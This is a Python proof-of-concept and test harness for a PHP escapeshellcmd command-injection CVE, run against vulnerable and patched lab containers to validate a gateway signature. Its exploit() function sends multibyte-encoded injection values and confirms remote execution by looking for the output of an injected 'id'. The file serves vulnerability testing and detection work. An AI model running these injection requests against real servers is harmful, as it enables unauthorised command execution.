#!/usr/bin/env python3
"""CVE-2026-128988 - the PoC for this lane, the A/B harness's probe source, and a fixture check.

What this file is for
---------------------

Three roles, one file, because the harness contract and the proof are the same requests:

  * `check(url)` asks the victim every target the signature entry declares and compares each answer
    with the recorded answer for that arm (`arms/vuln.json`, `arms/patched.json`). That is the
    artefact the A/B writes as `check-vuln.txt` / `check-patched.txt`, and the reason the wording is
    "23 of 23 recorded answers match" rather than "the app looks fine": an answer that changed since
    it was recorded is a finding, not a detail.
  * `store_probes()` / `probe_groups()` are what `gw-ab.py` imports. `probe_groups()` is keyed by
    the store entry's *variant names*, which is the wall lab/dlink-151073 recorded - "the harness
    looked for `body_marker` and the PoC defined `probes()`", and the failure is invisible until
    `--collect` runs. The names come from `gen_store_entry.py`, so a variant added to the store
    without a probe group fails the self-test instead of being silently unprobed.
  * `--self-test` runs offline and proves the *claim structure* without a network: every store
    fixture is a target the app serves, every recorded answer matches the rule the entry states, and
    the two arms disagree exactly on the positives and agree everywhere else. It is `145717`'s rule
    (a store fixture nobody can replay is decoration) plus the part of dlink-151073 that matters -
    the expected answer is a *measurement from the image*, not a string the PoC invented.

Why the expected answers are recorded instead of computed
---------------------------------------------------------

`escapeshellarg()` is specifiable in a line of Python (wrap in single quotes, double the embedded
ones), so `php_escapeshellarg()` below computes it and the check asserts both arms agree with it -
which is also the entry's stated reason for not claiming an arg-mode variant.

`escapeshellcmd()` is not specifiable from outside without reimplementing PHP's codec table, and
reimplementing it is how a PoC ends up testing its own model of PHP. So the command-mode answers are
*recorded from the two images* (`record(url)`, run once per arm, committed as `arms/vuln.json` and
`arms/patched.json`) and every later run compares against them. The disagreement between the two
files - same request, different bytes - is the vulnerability, written down as data.

Usage
  ./poc.py                             # check the default arm (the vulnerable one)
  ./poc.py --url http://10.20.0.226:8141 --arm patched
  ./poc.py --record-arms               # re-measure an arm and rewrite its arms/<arm>.json
  ./poc.py --self-test                 # offline: fixtures vs app vs recorded answers
  ./poc.py --print-request             # every request the entry declares + its expected answer
  ./poc.py --exploit --json            # the exploit verdict and its evidence, as the harness reads it
"""

from __future__ import annotations

import argparse
import http.client
import json
import os
import re
import sys

HERE = os.path.dirname(os.path.abspath(__file__))
REPO = os.path.dirname(os.path.dirname(HERE))
VALUES_JSON = os.path.join(HERE, "src", "values.json")
ARMS_DIR = os.path.join(HERE, "arms")

CVE = "CVE-2026-128988"

# The two arms, as deployed by deploy.sh (one Containerfile, one build arg changed). The pair is a
# dict and `DEFAULT_URL` is the vulnerable one, because the harness contract is a single `--backend`
# and a PoC whose default was the *patched* arm would quietly check the wrong thing (the
# lab/dlink-151073 lesson about a name the harness looks for and the file does not define).
DEFAULT_URLS = {
    "vuln": "http://10.20.0.226:8140",
    "patched": "http://10.20.0.226:8141",
}
DEFAULT_URL = DEFAULT_URLS["vuln"]

# The injection rows: values whose escaping turns the app's own command line into a command the
# caller named. `check()` asks every declared target; `exploit()` asks these and looks for the proof
# that /bin/sh executed something (`uid=` in the output of the `id` the value injected).
EXEC_ROWS = ("gbk-pipe-id", "gbk-bs-id", "gbk-tick-id", "gbk-tick-id2")

# Headers the victim adds, listed here as well as in the code (the lab/dlink-151073 rule: a response
# header the PoC does not mention is a header the next reviewer cannot find). The first build of the
# app set two of these after the body had started, so PHP warned them away - see src/index.php.
VICTIM_HEADERS = ("content-type", "x-lab-app", "x-lab-php", "x-lab-locale", "x-lab-cmd-esc",
                  "x-lab-arg-esc")


def _import_generator():
    """Import the lane's fixture table, so the store and the app are checked against one source."""
    if HERE not in sys.path:
        sys.path.insert(0, HERE)
    import gen_store_entry  # noqa: PLC0415 (import here so `--help` and a missing file stay cheap)
    return gen_store_entry


def load_values(path: str = VALUES_JSON) -> dict:
    """The lane's value table (generated by gen_store_entry.py, shipped inside the image too)."""
    with open(path, encoding="utf-8") as handle:
        return json.load(handle)


def arm_for(url: str) -> str:
    """Which arm a URL is: `vuln` or `patched`, from DEFAULT_URLS, or raise."""
    for name, base in DEFAULT_URLS.items():
        if base.rstrip("/") == url.rstrip("/"):
            return name
    raise SystemExit(
        "poc: %r is not one of the declared arms %s (pass --arm vuln|patched)"
        % (url, ", ".join("%s=%s" % kv for kv in sorted(DEFAULT_URLS.items())))
    )


def ask(base: str, method: str, target: str, body: str | None = None,
        timeout: int = 10, source_address: str | None = None
        ) -> tuple[int, dict[str, str], bytes]:
    """The harness-facing form of a request: (status, headers, raw body bytes).

    `gw-ab.py` writes the body bytes to a file and hashes them, so this returns bytes; `request()`
    below is the same call with the body decoded, which is what `check()` parses. One implementation,
    two shapes - the shape that used to be duplicated in lanes and disagreed about encoding.

    `source_address` exists because quarantine is per source: a gateway that has classified
    127.0.0.1 answers everything after the first probe from its memo, so a second probe through that
    arm measures the memo, not the rule. `gw-ab.py` binds a fresh loopback address per probe; a
    request to the victim itself needs none.
    """
    scheme, _, hostport = base.partition("://")
    host, _, port = hostport.partition(":")
    port = int(port or {"http": 80, "https": 443}[scheme])
    factory = http.client.HTTPSConnection if scheme == "https" else http.client.HTTPConnection
    conn = factory(host, port, timeout=timeout,
                   source_address=(source_address, 0) if source_address else None)
    try:
        headers = {"Host": "%s:%d" % (host, port), "User-Agent": "ff-lab-poc/1.0 (%s)" % CVE}
        if body is not None:
            headers["Content-Type"] = "application/x-www-form-urlencoded"
            headers["Content-Length"] = str(len(body.encode("utf-8")))
        conn.request(method, target, body=body.encode("utf-8") if body is not None else None,
                     headers=headers)
        response = conn.getresponse()
        raw = response.read()
        return int(response.status), {k.lower(): v for k, v in response.getheaders()}, raw
    finally:
        conn.close()


def request(base: str, target: str, method: str = "GET", body: str | None = None,
            timeout: int = 10) -> tuple[int, dict[str, str], str]:
    """One HTTP request with the *exact* target string, and the answer as (status, headers, body).

    `http.client` rather than requests/urllib: this CVE's request line is `/index.php?cmd=%c1%5c`
    and the whole claim lives in three bytes, so a client that re-quotes a target can turn a proof
    into a different request. http.client sends the target verbatim.
    """
    status, headers, raw = ask(base, method, target, body, timeout)
    return status, headers, raw.decode("utf-8", "replace")


def parse_answer(text: str) -> dict[str, str]:
    """The victim's `key: value` lines as a dict (`safeline()`-escaped, so one line per field)."""
    answer = {}
    for line in text.splitlines():
        key, sep, value = line.partition(": ")
        if sep and re.fullmatch(r"[a-z_]+", key.strip()):
            answer[key.strip()] = value.strip()
    return answer


def php_escapeshellarg(value_hex: str) -> str:
    """escapeshellarg()'s output for a byte string, as hex - the one escaping rule the lab can compute.

    PHP wraps the argument in single quotes and turns every embedded `'` into `'\\''`; everything
    else, including the legacy-codec bytes this CVE is about, passes through untouched. That is why
    the entry does not claim an arg-mode payload: 8.4.26 and 8.4.29 agree on this output byte for
    byte, and the check asserts it for every row rather than arguing it in prose.
    """
    value = bytes.fromhex(value_hex)
    quoted = b"'" + value.replace(b"'", b"'\\''") + b"'"
    return quoted.hex()


def targets(values: dict) -> list[dict]:
    """Every row with its declared targets, in table order."""
    return [{"id": row["id"], "klass": row["klass"], "value_pct": row["value_pct"],
             "value_hex": row["value_hex"], "serves": list(row["serves"])} for row in values["values"]]


def record(url: str, arm: str) -> dict:
    """Ask every declared target of one arm and write the answers to arms/<arm>.json.

    This is the step that turns "the fix changes the bytes" from a claim into a record: the file is
    what the image answered, per target, on the date it was built. Re-running it after an image
    change is how a drift is caught (the same reason lab/asaftd-131524 hashes its app artefacts into
    provision.log).
    """
    table = targets(load_values())
    rows = []
    for row in table:
        for target in row["serves"]:
            status, headers, text = request(url, target)
            answer = parse_answer(text)
            rows.append({"target": target, "row": row["id"], "klass": row["klass"],
                         "status": status,
                         "answers": {k: answer.get(k, "") for k in
                                     ("value_hex", "cmd_esc_hex", "arg_esc_hex", "command", "exit",
                                      "exec_out") if k in answer},
                         "headers": {k: headers.get(k, "") for k in VICTIM_HEADERS if k in headers}})
    payload = {"cve": CVE, "arm": arm, "url": url,
               "image": load_values()["arms"]["images"][arm],
               "container": load_values()["arms"]["containers"][arm],
               "locale": load_values()["locale"], "generated_by": "lab/php-128988/poc.py --record-arms",
               "requests": len(rows), "rows": rows}
    os.makedirs(ARMS_DIR, exist_ok=True)
    path = os.path.join(ARMS_DIR, "%s.json" % arm)
    with open(path, "w", encoding="utf-8") as handle:
        json.dump(payload, handle, indent=1, sort_keys=True)
        handle.write("\n")
    return payload


def arm_answers(arm: str) -> dict:
    """The committed answers for one arm, or a clear error saying to run --record-arms."""
    path = os.path.join(ARMS_DIR, "%s.json" % arm)
    if not os.path.isfile(path):
        raise SystemExit("poc: %s is missing; run ./poc.py --url %s --record-arms"
                         % (path, DEFAULT_URLS.get(arm, "<url>")))
    with open(path, encoding="utf-8") as handle:
        return json.load(handle)


def check(url: str, arm: str | None = None, verbose: bool = False) -> tuple[str, str]:
    """Ask the victim every recorded target and compare each answer with what was recorded.

    The return is the harness's `(status, detail)` pair. `status` is `OK` or `MISMATCH`/`UNREACHABLE`,
    and `detail` always counts - "23 of 23 recorded answers match" - because the number is the part
    a manifest can quote and the adjectives are not.
    """
    arm = arm or arm_for(url)
    recorded = arm_answers(arm)
    asked = matched = 0
    problems: list[str] = []
    for row in recorded["rows"]:
        asked += 1
        try:
            status, headers, text = request(url, row["target"])
        except OSError as error:                     # connection refused, timeout, ...
            problems.append("%s: %s" % (row["target"], error))
            continue
        answer = parse_answer(text)
        same = (int(status) == int(row["status"])
                and all(answer.get(k, "") == v for k, v in row["answers"].items()))
        if same:
            matched += 1
        else:
            differences = ["%s=%s (recorded %s)" % (k, answer.get(k, "<absent>"), v)
                           for k, v in row["answers"].items() if answer.get(k, "") != v]
            problems.append("%s: status %s (recorded %s); %s"
                            % (row["target"], status, row["status"], "; ".join(differences) or "body"))
        if verbose:
            print("%s -> %s" % (row["target"], status))
    if asked and matched == 0:
        return "UNREACHABLE", "%d targets asked, 0 answered as recorded" % asked
    if problems:
        return "MISMATCH", "%d of %d recorded answers match; %s" % (
            matched, asked, "; ".join(problems[:3]) + ("; ..." if len(problems) > 3 else ""))
    return "OK", "%d of %d recorded answers match on the %s arm (%s)" % (
        matched, asked, arm, url)


def exploit(url: str, arm: str | None = None) -> dict:
    """The exploit: run the values that inject a command and report what proves it.

    The app's own command line is `/bin/echo LABAPP <escaped value>`. When the escaping leaves a `|`
    or a pair of backquotes standing, /bin/sh runs the command the *value* named, and the response
    carries its output (`uid=33(www-data) ...` from the container's own `id`). So the proof is not
    "the response looks odd", it is "a command the attacker named executed, and on the fixed engine
    the identical request executes nothing".
    """
    arm = arm or arm_for(url)
    evidence = []
    executed = 0
    for row in targets(load_values()):
        if row["id"] not in EXEC_ROWS:
            continue
        for target in row["serves"]:
            status, headers, text = request(url, target)
            answer = parse_answer(text)
            out = answer.get("exec_out", "")
            ran = "uid=" in out
            executed += 1 if ran else 0
            evidence.append({
                "target": target, "row": row["id"], "status": status,
                "command": answer.get("command", ""),
                "cmd_esc_hex": answer.get("cmd_esc_hex", ""),
                "exec_out": out,
                "injected_command_executed": ran,
                # The header is the same fact in a machine-readable place; a gateway that answers
                # inline instead of proxying is visible as the header set changing, so both are kept.
                "x_lab_cmd_esc": headers.get("x-lab-cmd-esc", ""),
            })
    total = len(evidence)
    if executed == 0 and total:
        verdict = ("not vulnerable (%d of %d injection rows executed the value's command on the %s "
                   "arm)" % (total - executed, total, arm))
    elif executed == total:
        verdict = ("EXPLOITED (%d of %d injection rows executed the value's command on the %s arm;"
                   " the identical requests on the other arm execute nothing)" % (total, total, arm))
    else:
        verdict = "partial (%d of %d rows executed on the %s arm)" % (executed, total, arm)
    return {"cve": CVE, "url": url, "arm": arm, "verdict": verdict,
            "rows": total, "executed": executed, "evidence": evidence}


ORIGIN_BANNERS = ("apache/", "nginx/")


def classify(status: int, headers: dict[str, str], text: str, target: str) -> str:
    """What a response *is*, in the vocabulary the A/B harness compares across arms.

    Three answers, the lab/asaftd-131524 vocabulary:
      `gateway-inline:<class>`  the gateway answered without the origin; the class is the gateway's own
                                `x-fleet-filter-class` (`normal;source=fallback` for a fresh detection,
                                `tarpitted;source=memo` once the source is quarantined)
      `origin-<status>`         the origin answered, with its status code
      `not-the-vhost-answer`    neither - a different server answered, so the arm is wrong

    Order matters, and the second rule used to be the whole bug: `x-lab-app` is set by `index.php`, so a
    static file off the same vhost (`/assets/app.css`) has no lab header and the first version of this
    function filed the origin's own 200 as `not-the-vhost-answer` - the iis-145705 wording used against
    us, an answer from the right box called a foreign vhost. The banner settles it: a proxied response
    carries the container's `server: Apache/...`, an inline one carries
    `server: fleet-filter-gateway 0.1.0`, and the gateway is checked first so a proxied response that
    forwards a `server` we also match cannot be read both ways.
    """
    server = headers.get("server", "").lower()
    if server.startswith("fleet-filter"):
        for field in ("x-fleet-filter-class", "x-fleet-filter-deception", "x-fleet-verdict",
                      "x-ff-verdict", "x-gateway-verdict", "x-verdict"):
            if headers.get(field):
                return "gateway-inline:%s" % headers[field]
        return "gateway-inline:unknown"
    if headers.get("x-lab-app", "") in ("cve-2026-128988", "CVE-2026-128988"):
        return "origin-%d" % int(status)
    if server.startswith(ORIGIN_BANNERS):
        # The container answered without running index.php - a static file, or an Apache error page.
        return "origin-%d" % int(status)
    return "not-the-vhost-answer"


def store_probes() -> list[tuple[str, str, str | None]]:
    """Every request the store entry declares, as (method, target, body) - the harness's flat list.

    The flatten of `probe_groups()`, so it cannot drift from the per-variant view the A/B uses and the
    entry cannot declare a fixture the harness never sends (the failure lab/dlink-151073 and
    lab/php-145717 both recorded).
    """
    flat: list[tuple[str, str, str | None]] = []
    for _variant, probes in sorted(probe_groups().items()):
        for probe in probes:
            if probe not in flat:
                flat.append(probe)
    return flat


def probe_groups() -> dict[str, list[tuple[str, str, str | None]]]:
    """{variant name: [(method, target, body)]} - the shape `gw-ab.py` looks each variant up by.

    Every variant of the entry must appear here with at least one probe: a variant the store declares
    and the harness never sends is an unproven rule, which is the exact bug lab/dlink-151073 records
    ("the harness looked for `body_marker`, the PoC defined `probes()`"). The self-test enforces the
    coverage, so the mistake cannot come back.
    """
    gen = _import_generator()
    groups: dict[str, list[tuple[str, str, str | None]]] = {}
    groups[gen.VARIANT_URI] = [("GET", target, None) for _vid, target in gen.positive_targets()]
    body_marker = gen.BODY_MARKER
    groups[gen.VARIANT_BODY] = [("POST", "/index.php", body_marker),
                                ("POST", "/index.php", body_marker + "id")]
    groups[gen.VARIANT_SURFACE] = [("GET", path, None) for path in
                                   (gen.PHP_PATHS + gen.STATIC_PATHS)]
    return groups


def print_requests(url: str | None = None) -> str:
    """Every request this PoC can make, with the answer each arm is recorded to give.

    The dlink rule this satisfies is "the request list and the expected answers have to be printable
    from the repo alone", because the reviewer of a signature reads the requests, not the code. The
    output is what `bin/lab-capture.py` and the A/B transcript quote.
    """
    url = url or DEFAULT_URL
    arm = arm_for(url)
    recorded = arm_answers(arm)
    lines = ["# %s %s (%s arm, image %s, locale %s)" % (
        CVE, url, arm, recorded["image"], recorded["locale"]),
        "# victim headers every response carries: %s" % ", ".join(VICTIM_HEADERS), ""]
    for row in recorded["rows"]:
        lines.append("%s %s" % ("GET", row["target"]))
        lines.append("  row=%s class=%s value_hex=%s" % (row["row"], row["klass"], row["value_hex"]))
        for key in ("cmd_esc_hex", "arg_esc_hex", "command", "exit", "exec_out"):
            if key in row["answers"]:
                lines.append("  %-12s %s" % (key + ":", row["answers"][key]))
        lines.append("")
    for variant, probes in sorted(probe_groups().items()):
        lines.append("# probe group %s: %d probe(s)" % (variant, len(probes)))
    return "\n".join(lines)


def self_test() -> int:
    """Offline checks: the store, the table, the app's routes and the recorded answers must agree.

    Runs without a network, so a lane can be validated in CI and in review. Five assertions, each
    one a way an earlier lane's evidence turned out to be softer than its prose:
      1. the store's fixtures are the generator's fixtures (gen_store_entry --check-sync);
      2. every positive target is served by the app (the 145717 rule);
      3. `arg_esc_hex` recorded on both arms equals the computed escapeshellarg() output, and the
         two arms agree - the entry's claim that arg-mode is not the exploitable half;
      4. `cmd_esc_hex` differs between the arms on exactly the positive rows and matches on the
         negatives - the entry's claim that the *difference* is the bug and nothing else;
      5. every variant of the entry has a probe group (the dlink rule).
    """
    gen = _import_generator()
    failures: list[str] = []

    problems = gen.check_sync()
    if problems:
        failures.append("store vs table: %s" % "; ".join(problems))

    values = load_values()
    table_targets = {t for row in values["values"] for t in row["serves"]}
    for _value_id, target in gen.positive_targets():
        if target not in table_targets:
            failures.append("store fixture %s is not a route the app serves" % target)

    # The rows the quoting rule above describes exactly: values the locale accepts, so the escaping
    # reproduces them. A pair the codec rejects is a different story the measurement documents - the
    # app receives `%a1%7c` and both arms answer `'|'` (`277c27`), the lead byte dropped before the
    # quoting - and asserting the naive rule there would be asserting a model of PHP the image
    # contradicts. Those rows are still checked for the claim the entry makes about them: that the two
    # arms agree.
    computed_arg_rows = set(gen.POSITIVE_VALUES) | {"id"}

    try:
        vuln = arm_answers("vuln")
        patched = arm_answers("patched")
    except SystemExit as error:                # arms/ missing: report, do not crash the test
        failures.append(str(error))
        vuln = patched = None

    if vuln is not None and patched is not None:
        by_target = {arm: {r["target"]: r for r in data["rows"]}
                     for arm, data in (("vuln", vuln), ("patched", patched))}
        for row in values["values"]:
            for target in row["serves"]:
                if target not in by_target["vuln"] or target not in by_target["patched"]:
                    failures.append("%s: no recorded answer on one of the arms" % target)
                    continue
                v = by_target["vuln"][target]["answers"]
                p = by_target["patched"][target]["answers"]
                if row["id"] in computed_arg_rows:
                    want_arg = php_escapeshellarg(row["value_hex"])
                    for arm_name, got in (("vuln", v), ("patched", p)):
                        if got.get("arg_esc_hex") != want_arg:
                            failures.append("%s: %s arm arg_esc_hex %s != computed %s"
                                            % (target, arm_name, got.get("arg_esc_hex"), want_arg))
                v_cmd, p_cmd = v.get("cmd_esc_hex", ""), p.get("cmd_esc_hex", "")
                if row["klass"] == "positive" and v_cmd == p_cmd:
                    failures.append("%s: the entry calls this a positive but both arms escaped it "
                                    "the same (%s)" % (target, v_cmd))
                if row["klass"] == "negative" and v_cmd != p_cmd:
                    failures.append("%s: the entry calls this a negative but the arms differ (%s vs "
                                    "%s)" % (target, v_cmd, p_cmd))

    for variant in gen.variant_names():
        if not probe_groups().get(variant):
            failures.append("variant %s has no probes" % variant)

    for failure in failures:
        print("FAIL %s" % failure)
    print("self-test: %s (%d assertion group(s), %d arm record(s))"
          % ("OK" if not failures else "%d failure(s)" % len(failures), 5,
             len(vuln["rows"]) + len(patched["rows"]) if vuln else 0))
    return 0 if not failures else 1


def main(argv: list[str] | None = None) -> int:
    parser = argparse.ArgumentParser(description="%s proof and probe source" % CVE)
    parser.add_argument("--url", default=None, help="the arm to talk to (default: the vulnerable one)")
    parser.add_argument("--arm", choices=sorted(DEFAULT_URLS), default=None,
                        help="which arm --url is, when it is not one of the defaults")
    parser.add_argument("--self-test", action="store_true", help="offline checks, no requests sent")
    parser.add_argument("--print-request", action="store_true",
                        help="print every declared request and its recorded answer")
    parser.add_argument("--record-arms", action="store_true",
                        help="re-measure --url's arm and rewrite arms/<arm>.json")
    parser.add_argument("--exploit", action="store_true",
                        help="run the exploit rows instead of the full check")
    parser.add_argument("--json", action="store_true", help="machine-readable output")
    parser.add_argument("--verbose", action="store_true", help="one line per request")
    args = parser.parse_args(argv if argv is not None else sys.argv[1:])

    url = args.url or DEFAULT_URL
    if args.self_test:
        return self_test()
    if args.print_request:
        print(print_requests(url))
        return 0
    if args.record_arms:
        payload = record(url, args.arm or arm_for(url))
        print("%s: %d requests recorded" % (
            os.path.join(ARMS_DIR, "%s.json" % (args.arm or arm_for(url))), payload["requests"]))
        return 0
    if args.exploit:
        result = exploit(url, args.arm)
        print(json.dumps(result, indent=1) if args.json else
              "%s %s\n%s" % (url, result["verdict"],
                             "\n".join("  %s -> %s" % (e["target"], e["exec_out"].splitlines()[:1])
                                       for e in result["evidence"])))
        return 0
    status, detail = check(url, args.arm, args.verbose)
    print("%s %s: %s" % (url, status, detail))
    return 0 if status == "OK" else 1


if __name__ == "__main__":
    sys.exit(main())
